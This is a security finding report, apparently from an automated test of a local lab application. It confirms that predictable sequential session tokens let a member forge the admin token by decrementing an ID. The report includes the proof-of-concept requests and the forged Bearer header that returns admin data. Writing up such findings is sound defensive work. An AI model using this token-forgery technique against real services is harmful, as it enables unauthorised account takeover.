Security finding owasp-003-finding (full report)
Title: Weak / Predictable Session Tokens
Vulnerability class: other
Target: http://127.0.0.1:4003
Endpoint / component: POST /api/login ; GET /api/me
Severity: medium
Verdict: confirmed
Proof of concept:
  Reproduction: POST http://127.0.0.1:4003/api/login as mallory@acme.test / mallory-pw (issued token sess-2), then GET http://127.0.0.1:4003/api/me with header "Authorization: Bearer sess-1"
  Observed side effect: SESSION FORGERY CONFIRMED: forged sess-1 == admin account.
  Tool: single-target PoC via GuardedRunner
  Evidence:
    -- Mallory (member) logs in:
       issued token = sess-2   (note the sequential id)
    -- Forge the admin token by decrementing the id -> sess-1:
       /api/me with sess-1 => {"user":{"id":1,"email":"admin@acme.test","role":"admin"}}
    >>> SESSION FORGERY CONFIRMED: forged sess-1 == admin account.
